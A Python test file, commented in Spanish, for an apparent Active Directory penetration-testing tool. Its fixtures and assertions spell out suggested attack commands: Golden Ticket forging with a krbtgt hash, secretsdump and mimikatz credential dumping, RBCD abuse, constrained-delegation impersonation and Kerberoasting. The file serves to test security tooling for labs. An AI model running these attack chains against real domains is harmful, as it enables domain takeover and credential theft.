    # COMPLETO ('administrator@dominio'): el pelado dio constraint-violation en vivo (fluffy).
    assert any("ESC16" in n and "-upn administrator@" in n and "-user VICTIMA update" in n for n in _mefind["next"])
    assert not any("ESC16" in n and "-upn administrator -user" in n for n in _mefind["next"])   # ya NO pelado
    # 2.21.0 G15: recordatorio ÚNICO de los ESC que certipy find NO detecta (ESC5/10/12/14)
    _blind = [n for n in _mefind["next"] if "NO detecta ESC5/ESC10/ESC12/ESC14" in n]
    assert len(_blind) == 1 and "altSecurityIdentities" in _blind[0] and "-ldap-shell" in _blind[0]
    assert not any("-oids" in n for n in _mefind["next"])   # NO se inventa un flag que certipy no tiene
    assert not any("TEMPLATE_DENIED" in n for n in _mefind["next"])   # sin ESC1 → la rama MAQ no dispara

    # ESC8-only (sin plantillas vulnerables): 'certipy find -vulnerable' SOLO marca la CA
    # ('[!] Vulnerabilities: ESC8 : Web Enrollment is enabled over HTTP.'), 0 plantillas — bug
    # real (operator-reported en vivo, HTB Cicada): antes de este fix, el hallazgo decía
    # "plantilla(s) vulnerable(s) ESC8" y adjuntaba un 'certipy req -template TEMPLATE' SIN
    # plantilla real que pedir (placeholder no sustituible, _pcf['templates'] vacío) — ESC8 se
    # explota por relay NTLM contra /certsrv, no pidiendo una plantilla.
    def _fake_certipy_esc8_only(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY_ESC8":
            return 0, ("[*] Finding certificate templates\n"
                       "[*] Found 1 Certificate Authority(s)\n"
                       "Certificate Authorities\n    0\n      CA Name  : cicada-DC01-CA\n"
                       "      [!] Vulnerabilities: ESC8 : Web Enrollment is enabled over HTTP.\n")
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.129.1.255 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.129.1.255 389 DC01 [+] cicada.vl\\Rosie.Powell:Cicada123"
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_certipy_esc8_only, (lambda: "FAKE_CERTIPY_ESC8"))
    _esc8o_res = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_esc8o_res, "FAKE_NXC", "ldap", "10.129.1.255", "Rosie.Powell", "Cicada123",
                    False, False, True, 389, 389, None, domain="cicada.vl")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert any("Web Enrollment por HTTP (ESC8)" in t for _s, t in _esc8o_res["findings"]), _esc8o_res["findings"]
    assert not any("plantilla(s) vulnerable" in t for _s, t in _esc8o_res["findings"]), _esc8o_res["findings"]
    assert not any("certipy req" in n and "-template" in n for n in _esc8o_res["next"]), _esc8o_res["next"]

    # 2.10.0 G3: SIN certipy pero con ldapsearch + dominio → enum AD CS por LDAP puro (3 comandos:
    # ldapsearch pKICertificateTemplate + nxc -M adcs + msf ldap_esc_vulnerable_cert_finder), con PASS
    # placeholder (nunca el secreto del operador). Si no hay ldapsearch, NO sale nada de esto.
    def _fake_ldap_no_certipy(cmd, timeout=None, quiet=False, **kw):
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_no_certipy, (lambda: None), (lambda t: t == "ldapsearch"))
    try:
        _g3res = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin, have)
    _g3find = next(r for r in _g3res if r["proto"] == "reuse-ldap")
    assert "certipy" in _g3find["missing"]
    _adcs_ldap = [n for n in _g3find["next"]
                  if "pKICertificateTemplate" in n or "-M adcs" in n or "ldap_esc_vulnerable_cert_finder" in n]
    assert len(_adcs_ldap) == 3
    assert any("msPKI-Certificate-Name-Flag" in n for n in _adcs_ldap)   # ldapsearch: ESC1 a mano
    # H5: la credencial REAL se rellena (nxc -M adcs y LDAPPassword de msf); el ldapsearch usa '-W'
    # (pregunta la contraseña, sin secreto en claro). Antes salía '-u <user> -p PASS' que no autentica.
    assert any("-M adcs" in n and "-p Secret123" in n for n in _adcs_ldap), _adcs_ldap
    assert any("pKICertificateTemplate" in n and " -W " in n for n in _adcs_ldap), _adcs_ldap
    assert not any("-p PASS" in n for n in _adcs_ldap), _adcs_ldap
    assert any("inlanefreight.local" in n for n in _adcs_ldap)

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_no_certipy, (lambda: None), (lambda t: False))
    try:
        _g3res_no = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                         [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin, have)
    _g3find_no = next(r for r in _g3res_no if r["proto"] == "reuse-ldap")
    assert not any("pKICertificateTemplate" in n for n in _g3find_no["next"])   # sin ldapsearch → no sale

    # Sugerencias nuevas de _creds_enum (LDAP) tras MAQ>0 / trust padre-hijo / DCSync: addcomputer.py+
    # rbcd.py, raiseChild.py y ticketer.py — las tres SOLO como next-step (texto), nunca ejecutadas.
    # dacledit.py (ACLs de objetos de alto valor) sale con solo tener dominio conocido, sin depender
    # de ningún hallazgo concreto.
    _real_sd_bin = globals()["_secretsdump_bin"]

    def _fake_ldap_full_chain(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_SECRETSDUMP":
            return 0, "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:16e26ba33e455a8c338142af8d89ffbc:::\n"
        if cmd[0] == "ldapsearch":
            return 0, ("dn: CN=child,CN=System,DC=child,DC=corp,DC=local\n"
                       "trustPartner: corp.local\ntrustDirection: 3\ntrustType: 2\ntrustAttributes: 32\n\n")
        if "-M" in cmd and "maq" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [+] MachineAccountQuota: 10"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] child\\wley:Password123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_full_chain, (lambda: None), (lambda: "FAKE_SECRETSDUMP"),
        (lambda t: t == "ldapsearch"))
    try:
        _chres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wley", "Password123")], domain="child.corp.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin, _real_sd_bin, have)
    _chfind = next(r for r in _chres if r["proto"] == "reuse-ldap")
    # M1: nombre de binario resuelto por _impacket_suggest_bin ('impacket-addcomputer' en Kali,
    # 'addcomputer.py' con el repo clonado) → se casa por el STEM, no por la forma exacta.
    assert any("addcomputer" in n and "MachineAccountQuota" in n for n in _chfind["next"])
    assert any("rbcd" in n and "-delegate-from 'EVIL$'" in n for n in _chfind["next"])
    assert any("raiseChild.py" in n and "child.corp.local/wley" in n and "corp.local" in n for n in _chfind["next"])
    assert any("dacledit" in n and "DC=child,DC=corp,DC=local" in n for n in _chfind["next"])
    assert any("-M badsuccessor" in n and "Windows Server 2025" in n for n in _chfind["next"])
    # P7-A: Golden Ticket = cadena MANUAL completa con el hash de krbtgt ya puesto — forjar (ticketer
    # con el SID del dominio) → usar (psexec -k con el .ccache), más cómo sacar el SID (lookupsid).
    assert any("impacket-ticketer" in n and "16e26ba33e455a8c338142af8d89ffbc" in n and "DOMAIN_SID" in n
               and "-domain child.corp.local" in n for n in _chfind["next"]), _chfind["next"]
    assert any("impacket-lookupsid" in n for n in _chfind["next"]), _chfind["next"]            # cómo sacar el domain SID
    assert any("KRB5CCNAME=Administrator.ccache" in n and "impacket-psexec -k -no-pass" in n
               for n in _chfind["next"]), _chfind["next"]                                       # usar el ticket forjado
    assert any("Password123" in n for n in _chfind["next"])   # dacledit.py la lleva en la URL, en claro por defecto

    # Mismo escenario pero con is_hash=True: addcomputer.py/rbcd.py/dacledit.py deben llevar
    # '-hashes ***' — bug real encontrado por inspección: con is_hash=True, el ':' del ident queda
    # vacío y, SIN '-hashes', el comando sugerido autenticaría con contraseña VACÍA en vez de con
    # el hash (mismo patrón que shown_hs/k_auth ya usa para GetUserSPNs/secretsdump más abajo).
    # (raiseChild.py NO se prueba aquí: ese next-step vive dentro del 'if domain and sec_file...'
    # del trust lookup, y sec_file solo existe con secreto EN CLARO — con is_hash=True nunca sale.)
    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_full_chain, (lambda: None), (lambda: "FAKE_SECRETSDUMP"),
        (lambda t: t == "ldapsearch"))
    try:
        _chres_h = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                        [("wley", "8846f7eaee8fb117ad06bdd830b7586c")], domain="child.corp.local",
                                        is_hash=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin, _real_sd_bin, have)
    _chfind_h = next(r for r in _chres_h if r["proto"] == "reuse-ldap")
    assert any("addcomputer" in n and "-hashes ***" in n for n in _chfind_h["next"])
    assert any("rbcd" in n and "-hashes ***" in n for n in _chfind_h["next"])
    assert any("dacledit" in n and "-hashes ***" in n for n in _chfind_h["next"])
    assert not any("raiseChild.py" in n for n in _chfind_h["next"])   # sec_file no existe con is_hash=True → no sale
    assert any("8846f7eaee8fb117ad06bdd830b7586c" in n for n in _chfind_h["next"])   # -M badsuccessor lleva shown_auth, en claro por defecto

    # pre2k: cuentas de equipo pre-creadas (ldapsearch con userAccountControl=4128, mismo bind
    # que los trusts) → hallazgo 'alta' con los nombres + sugerencia MANUAL '-M pre2k' (palantir
    # NO prueba la contraseña por defecto él mismo, solo detecta que las cuentas existen).
    def _fake_ldap_pre2k(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_SECRETSDUMP":
            return 0, ""
        if cmd[0] == "ldapsearch":
            joined = " ".join(cmd)
            if "userAccountControl=4128" in joined:
                return 0, "dn: CN=LEGACY01,CN=Computers,DC=child,DC=corp,DC=local\nsAMAccountName: LEGACY01$\n\n"
            if "1.4.803:=524288" in joined:
                return 0, "dn: CN=FILE01,CN=Computers,DC=child,DC=corp,DC=local\nsAMAccountName: FILE01$\n\n"
            if "1.4.803:=67108864" in joined:   # PARTIAL_SECRETS_ACCOUNT → RODC, con PRP + cuenta ya cacheada
                return 0, ("dn: CN=RODC01,OU=Domain Controllers,DC=child,DC=corp,DC=local\n"
                           "sAMAccountName: RODC01$\n"
                           "dNSHostName: rodc01.child.corp.local\n"
                           "managedBy: CN=Jim Davis,CN=Users,DC=child,DC=corp,DC=local\n"
                           "msDS-RevealOnDemandGroup: CN=Allowed RODC Password Replication Group,CN=Users,DC=child,DC=corp,DC=local\n"
                           "msDS-NeverRevealGroup: CN=Denied RODC Password Replication Group,CN=Users,DC=child,DC=corp,DC=local\n"
                           "msDS-RevealedUsers: CN=svc_backup,CN=Users,DC=child,DC=corp,DC=local\n\n")
            if "sAMAccountName=krbtgt_*" in joined:   # R2: krbtgt PROPIA del RODC
                return 0, "dn: CN=krbtgt_55123,CN=Users,DC=child,DC=corp,DC=local\nsAMAccountName: krbtgt_55123\n\n"
            if "msDS-AllowedToDelegateTo=*" in joined:   # D1: constrained deleg CON transición de protocolo
                return 0, ("dn: CN=WEB01,CN=Computers,DC=child,DC=corp,DC=local\n"
                           "sAMAccountName: WEB01$\n"
                           "msDS-AllowedToDelegateTo: cifs/dc01.child.corp.local\n"
                           "userAccountControl: 16843264\n\n")   # 0x1010200: WORKSTATION_TRUST | TRUSTED_TO_AUTH_FOR_DELEGATION
            if "msDS-AllowedToActOnBehalfOfOtherIdentity=*" in joined:   # D2: RBCD ya configurado
                return 0, "dn: CN=SQL01,CN=Computers,DC=child,DC=corp,DC=local\nsAMAccountName: SQL01$\n\n"
            if "msDS-KeyCredentialLink=*" in joined:   # D3: Shadow Credentials ya puestas
                return 0, "dn: CN=Alice,CN=Users,DC=child,DC=corp,DC=local\nsAMAccountName: alice\n\n"
            return 0, ""   # trustedDomain: vacío, sin trusts en este fixture
        if "-M" in cmd and "maq" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [+] MachineAccountQuota: 0"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] child\\wley:Password123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_pre2k, (lambda: None), (lambda: "FAKE_SECRETSDUMP"),
        (lambda t: t == "ldapsearch"))
    try:
        _p2res = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wley", "Password123")], domain="child.corp.local",
                                      dc_host="dc01.child.corp.local")
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"], globals()["_secretsdump_bin"], globals()["have"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin, _real_sd_bin, have)
    _p2find = next(r for r in _p2res if r["proto"] == "reuse-ldap")
    assert any(s == "alta" and "pre-creada" in t and "LEGACY01$" in t for s, t in _p2find["findings"])
    assert any("-M pre2k" in n and "1 cuenta" in n for n in _p2find["next"])
    assert any("Password123" in n for n in _p2find["next"])   # dacledit.py la lleva en la URL, en claro por defecto
    # Delegación sin restricciones: mismo fixture, misma pasada — FILE01$ (NO DC) con el flag.
    assert any(s == "critica" and "delegación SIN RESTRICCIONES" in t and "FILE01$" in t for s, t in _p2find["findings"])
    assert any("Rubeus.exe monitor" in n for n in _p2find["next"])
    # RODC: ldapsearch con userAccountControl:...:=67108864 (PARTIAL_SECRETS_ACCOUNT) → hallazgo
    # 'media' (existe un RODC + corrige la expectativa del DCSync: NO da el krbtgt del dominio) y,
    # como el fixture trae msDS-RevealedUsers, 'critica' (hay credenciales YA cacheadas en el RODC).
    assert any(s == "media" and "RODC detectado" in t and "RODC01$" in t and "krbtgt" in t
               for s, t in _p2find["findings"]), _p2find["findings"]
    assert any(s == "critica" and "CACHEADAS" in t and "svc_backup" in t and "RODC01$" in t
               for s, t in _p2find["findings"]), _p2find["findings"]
    assert any("--query" in n and "RODC01$" in n and "RevealOnDemand" in n for n in _p2find["next"]), _p2find["next"]
    assert any("secretsdump" in n.lower() and "rodc01.child.corp.local" in n for n in _p2find["next"]), _p2find["next"]
    assert any("Allowed RODC Password Replication Group" in n and "OBJETIVO_PRIVILEGIADO" in n
               for n in _p2find["next"]), _p2find["next"]
    assert any("managedBy" in n and "Jim Davis" in n for n in _p2find["next"]), _p2find["next"]

    # _parse_rodc_ldap en frío (sin red): el filtro ya garantiza que cada bloque ES un RODC; extrae
    # nombre + atributos de la PRP (multivaluados) + managedBy. [] si no hay bloque con sAMAccountName.
    _rodc_ldif = ("dn: CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb\n"
                  "sAMAccountName: RODC01$\n"
                  "dNSHostName: rodc01.garfield.htb\n"
                  "managedBy: CN=Jim Davis,CN=Users,DC=garfield,DC=htb\n"
                  "msDS-RevealOnDemandGroup: CN=Allowed RODC Password Replication Group,CN=Users,DC=garfield,DC=htb\n"
                  "msDS-RevealedUsers: CN=svc_sql,CN=Users,DC=garfield,DC=htb\n"
                  "msDS-RevealedUsers: CN=helpdesk,CN=Users,DC=garfield,DC=htb\n\n")
    _rodc = _parse_rodc_ldap(_rodc_ldif)
    assert len(_rodc) == 1 and _rodc[0]["name"] == "RODC01$"
    assert _rodc[0]["dns"] == "rodc01.garfield.htb"
    assert _rodc[0]["managedby"] == "CN=Jim Davis,CN=Users,DC=garfield,DC=htb"
    assert _rodc[0]["revealed"] == ["CN=svc_sql,CN=Users,DC=garfield,DC=htb", "CN=helpdesk,CN=Users,DC=garfield,DC=htb"]
    assert _rodc[0]["reveal_on_demand"] == ["CN=Allowed RODC Password Replication Group,CN=Users,DC=garfield,DC=htb"]
    assert _rodc[0]["never_reveal"] == []   # ausente en el fixture → lista vacía, no revienta
    assert _parse_rodc_ldap("") == [] and _parse_rodc_ldap("dn: CN=x\ndNSHostName: x\n\n") == []  # sin sAMAccountName
    # Helpers LDIF: multivaluado, primer valor, y SALTAR base64 ('attr:: …') para no mostrar basura.
    assert _ldif_all("a: 1\nA: 2\nb: 3", "a") == ["1", "2"]   # case-insensitive
    assert _ldif_first("x: uno\nx: dos", "x") == "uno" and _ldif_first("y: 1", "x") == ""
    assert _ldif_all("cn:: Sm9zw6k=", "cn") == []            # base64 ('::') se omite, no se decodifica mal
    assert _rdn_cn("CN=Jim Davis,CN=Users,DC=g,DC=htb") == "Jim Davis"
    assert _rdn_cn("svc_backup") == "svc_backup" and _rdn_cn("") == ""

    # R1: las cuentas cacheadas del RODC (svc_backup) → pool de identidades + nota de spray/relay.
    assert any("cuentas cacheadas" in n and "svc_backup" in n and "spray/relay" in n for n in _p2find["next"]), _p2find["next"]
    # R2: krbtgt_NNNNN (la krbtgt PROPIA del RODC) → hallazgo 'info' (confirma RODC + tickets scoped).
    assert any(s == "info" and "krbtgt de RODC" in t and "krbtgt_55123" in t for s, t in _p2find["findings"]), _p2find["findings"]
    # R2-next: cadena de forja del Golden Ticket RODC-scoped (visto en vivo, HTB Garfield) — el
    # NÚMERO del RODC (55123) sale SOLO del propio nombre 'krbtgt_55123', sin adivinar, y
    # '-rodcNo' es justo lo que limita el ticket al alcance de ESE RODC (sin él, ticketer.py
    # forjaría un Golden Ticket de DOMINIO con una clave que no es la del dominio → falla en el KDC).
    _p2next = " ".join(_p2find["next"])
    assert "impacket-lookupsid" in _p2next and "Domain SID is" in _p2next, _p2next
    assert "-rodcNo 55123" in _p2next and "-aesKey AES256_KEY_DE_krbtgt_55123" in _p2next, _p2next
    assert "lsadump::lsa /inject /name:krbtgt_55123" in _p2next, _p2next
    assert "impacket-wmiexec -k -no-pass" in _p2next and "NETBIOS-DEL-RODC" in _p2next, _p2next
    # D1: delegación restringida CON transición de protocolo (UAC 16843264 lleva el bit 0x1000000)
    # → 'critica', con el getST -impersonate contra el SPN delegado real.
    assert any(s == "critica" and "delegación RESTRINGIDA" in t and "WEB01$" in t and "transición de protocolo" in t
               for s, t in _p2find["findings"]), _p2find["findings"]
    assert any("getST" in n and "-impersonate administrator" in n and "cifs/dc01.child.corp.local" in n
               for n in _p2find["next"]), _p2find["next"]
    # D2: RBCD YA configurado (msDS-AllowedToActOnBehalfOfOtherIdentity poblado) → 'alta' + bloodyAD get.
    assert any(s == "alta" and "RBCD YA configurado" in t and "SQL01$" in t for s, t in _p2find["findings"]), _p2find["findings"]
    assert any("AllowedToActOnBehalfOfOtherIdentity" in n and "SQL01$" in n for n in _p2find["next"]), _p2find["next"]
    # D3: Shadow Credentials ya puestas (msDS-KeyCredentialLink en cuenta de persona) → 'media' + certipy.
    assert any(s == "media" and "KeyCredentialLink" in t and "alice" in t for s, t in _p2find["findings"]), _p2find["findings"]
    # 'certipy' se reescribe al binario resuelto (certipy-ad por defecto): se casa por 'shadow list'.
    assert any("shadow list" in n and "alice" in n for n in _p2find["next"]), _p2find["next"]

    # _ldif_samaccountnames en frío: nombres de sAMAccountName por bloque, dedup preservando orden.
    assert _ldif_samaccountnames("dn: x\nsAMAccountName: A$\n\ndn: y\nsAMAccountName: B$\n\n") == ["A$", "B$"]
    assert _ldif_samaccountnames("dn: x\nsAMAccountName: A$\n\ndn: y\nsAMAccountName: A$\n\n") == ["A$"]   # dedup
    assert _ldif_samaccountnames("") == [] and _ldif_samaccountnames("dn: x\ndNSHostName: x\n\n") == []
    # _parse_constrained_deleg: nombre + SPN objetivo (multivaluado) + transición de protocolo (bit 0x1000000).
    _cd = _parse_constrained_deleg(
        "dn: CN=WEB01\nsAMAccountName: WEB01$\nmsDS-AllowedToDelegateTo: cifs/dc\n"
        "msDS-AllowedToDelegateTo: http/dc\nuserAccountControl: 16843264\n\n")
    assert len(_cd) == 1 and _cd[0]["name"] == "WEB01$" and _cd[0]["targets"] == ["cifs/dc", "http/dc"]
    assert _cd[0]["protocol_transition"] is True   # 16843264 & 0x1000000 (TRUSTED_TO_AUTH_FOR_DELEGATION)
    _cd2 = _parse_constrained_deleg("dn: x\nsAMAccountName: SVC$\nmsDS-AllowedToDelegateTo: cifs/x\nuserAccountControl: 4096\n\n")
    assert _cd2[0]["protocol_transition"] is False and _cd2[0]["targets"] == ["cifs/x"]   # 4096 sin el bit
    assert _parse_constrained_deleg("") == [] and _parse_constrained_deleg("dn: x\nsAMAccountName: Y$\n\n")[0]["targets"] == []
    # _spn_targets_dc: ¿el SPN delegado apunta al DC? (decide si constrained-deleg+PT entra al grafo como DA)
    assert _spn_targets_dc(["cifs/dc01.child.corp.local"], "dc01.child.corp.local") is True   # cifs contra el DC
    assert _spn_targets_dc(["cifs/DC01.CHILD.CORP.LOCAL"], "dc01.child.corp.local") is True   # case-insensitive
    assert _spn_targets_dc(["cifs/dc01"], "DC01") is True                                     # nombre corto vs corto
    assert _spn_targets_dc(["ldap/anything.corp.local"], None) is True                        # ldap SOLO vive en un DC
    assert _spn_targets_dc(["GC/x.corp.local"], "") is True                                   # global catalog idem
    assert _spn_targets_dc(["cifs/fileserver.corp.local"], "dc01.corp.local") is False        # miembro ≠ DC → no escala
    assert _spn_targets_dc(["http/web01:8080"], "dc01.corp.local") is False                   # con puerto, miembro
    assert _spn_targets_dc(["cifs/fileserver"], None) is False and _spn_targets_dc([], "dc01") is False
    assert _spn_targets_dc(["noslash"], "dc01") is False                                      # SPN mal formado → no peta
    # Fixture D1 (WEB01$ → cifs/dc01.child.corp.local, PT): el hallazgo trae 'hacia un servicio del DC'
    # y, por tanto, la arista constrained_pt existe en el grafo de ataque (camino a DA real).
    assert any(s == "critica" and "transición de protocolo" in t and "hacia un servicio del DC" in t
               and "WEB01$" in t for s, t in _p2find["findings"]), _p2find["findings"]

    # _parse_ldap_pre2k en frío (sin red): [] si no hay ningún bloque con sAMAccountName.
    assert _parse_ldap_pre2k("dn: CN=x,DC=y\ntrustPartner: z\n\n") == []
    assert _parse_ldap_pre2k("") == []
    assert _parse_ldap_pre2k(
        "dn: CN=A\nsAMAccountName: A$\n\ndn: CN=B\nsAMAccountName: B$\n\n") == ["A$", "B$"]
    # _parse_unconstrained_delegation: mismo parseo LDIF, filtro YA excluye los DC (primaryGroupID=516).
    assert _parse_unconstrained_delegation("dn: CN=FILE01\nsAMAccountName: FILE01$\n\n") == ["FILE01$"]
    assert _parse_unconstrained_delegation("") == []

    # Sin dominio conocido todavía (domain=None, el caso normal: Fase 5d corre antes de
    # discover_domains()): certipy NO se ejecuta a ciegas con un dominio adivinado — se
    # deja como sugerencia con el placeholder "DOMINIO" (igual que GetNPUsers.py de Kerberos).
    _certipy_cmds2 = []

    def _fake_ldap_certipy_track(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_CERTIPY":
            _certipy_cmds2.append(cmd)
            return 0, ""
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_certipy_track, (lambda: "FAKE_CERTIPY"))
    try:
        _cres2 = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wwhite", "Secret123")])   # domain=None
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["certipy_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_certipy_bin)
    assert _certipy_cmds2 == []   # sin dominio: ni se intenta ejecutar
    _cfind2 = next(r for r in _cres2 if r["proto"] == "reuse-ldap")
    assert any("certipy find" in n and "@DOMINIO" in n for n in _cfind2["next"])

    # AS-REP roast / Kerberoast: con dominio conocido, _creds_enum usa impacket-GetNPUsers y
    # impacket-GetUserSPNs (-request, sin wordlist) en vez de nxc --asreproast/--kerberoasting
    # (pedido explícito del operador, 09-nov: primero AS-REP, luego "kerberoasting que sea con
    # impacket-getuserspn") — mismo patrón que certipy: identidad+contraseña van LITERALES en
    # el argv real (impacket no admite -p por fichero); el comando GUARDADO/mostrado respeta
    # SHOW_SECRETS/--hide-secrets para la contraseña; sin dominio se deja como sugerencia manual
    # con el placeholder "DOMINIO", nunca se ejecuta.
    _real_impacket_suggest = globals()["_impacket_suggest_bin"]
    _getnp_cmds, _getspn_cmds = [], []

    def _fake_getnp_suggest(script):
        if script == "GetNPUsers":
            return "FAKE_GETNPUSERS"
        if script == "GetUserSPNs":
            return "FAKE_GETUSERSPNS"
        return _real_impacket_suggest(script)

    def _fake_ldap_with_getnp(cmd, timeout=None, quiet=False, **kw):
        # impacket REAL (GetUserSPNs.py: 'if fd is None: print else: fd.write'): con -outputfile los
        # hashes van SOLO al fichero y stdout trae únicamente la tabla de SPN (G1).
        if cmd[0] == "FAKE_GETNPUSERS":
            _getnp_cmds.append(cmd)
            Path(cmd[cmd.index("-outputfile") + 1]).write_text(
                "$krb5asrep$23$mmorgan@INLANEFREIGHT.LOCAL:hash\n"
                "$krb5asrep$23$ygroce@INLANEFREIGHT.LOCAL:hash\n")
            return 0, "Impacket v0.13.1"
        if cmd[0] == "FAKE_GETUSERSPNS":
            _getspn_cmds.append(cmd)
            Path(cmd[cmd.index("-outputfile") + 1]).write_text("$krb5tgs$23$*svc_sql$INLANEFREIGHT.LOCAL$cifs~hash\n")
            return 0, "ServicePrincipalName  Name  MemberOf\n----  ----  ----\ncifs/x  svc_sql"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    import tempfile as _tf_g1
    _g1_dir = Path(_tf_g1.mkdtemp())
    _real_have_g1 = globals()["have"]
    globals()["have"] = lambda name: name.startswith("FAKE_") or _real_have_g1(name)
    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_with_getnp, _fake_getnp_suggest)
    try:
        _gres = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                     [("wwhite", "Secret123")], domain="inlanefreight.local", base=_g1_dir)
    finally:
        globals()["have"] = _real_have_g1
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest)
    assert len(_getnp_cmds) == 1
    assert "inlanefreight.local/wwhite:Secret123" in _getnp_cmds[0]   # identidad real (impacket: sin -p por fichero)
    assert "-request" in _getnp_cmds[0] and "-dc-ip" in _getnp_cmds[0]
    assert any(a.endswith("asrep.txt") for a in _getnp_cmds[0])        # ya no 'asrep_nxc.txt' (no lo escribe nxc)
    assert len(_getspn_cmds) == 1
    assert "inlanefreight.local/wwhite:Secret123" in _getspn_cmds[0]
    assert "-request" in _getspn_cmds[0] and "-dc-ip" in _getspn_cmds[0]
    assert any(a.endswith("kerb.txt") for a in _getspn_cmds[0])        # ya no 'kerb_nxc.txt' (no lo escribe nxc)
    _gfind = next(r for r in _gres if r["proto"] == "reuse-ldap")
    _gstep = next(s for s in _gfind["steps"] if "FAKE_GETNPUSERS" in s["cmd"])
    assert "Secret123" in _gstep["cmd"]  # comando GUARDADO/mostrado en claro por defecto (--hide-secrets lo enmascara)
    _kstep = next(s for s in _gfind["steps"] if "FAKE_GETUSERSPNS" in s["cmd"])
    assert "Secret123" in _kstep["cmd"]
    assert any(sev == "alta" and "2 hash(es) de AS-REP" in t for sev, t in _gfind["findings"])
    assert any(sev == "alta" and "1 hash(es) de Kerberoast" in t for sev, t in _gfind["findings"])

    # Regresión (mensaje engañoso #2 de la auditoría): impacket no instalado (FileNotFoundError
    # al lanzar GetUserSPNs/GetNPUsers) hace que run_capture devuelva rc=None — IGUAL que un
    # timeout real — y el paso se anotaba "CORTADO por timeout" sin más. Con have() diciendo que
    # el binario NO existe, debe ir a res["missing"] y la nota debe decir "no está instalado",
    # nunca "timeout".
    _real_have_g1b = globals()["have"]
    globals()["have"] = lambda name: not name.startswith("FAKE_")   # FAKE_GETNPUSERS/FAKE_GETUSERSPNS "no instalados"

    def _fake_missing_impacket(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] in ("FAKE_GETNPUSERS", "FAKE_GETUSERSPNS"):
            return None, ""   # FileNotFoundError real (run_capture) con el binario ausente
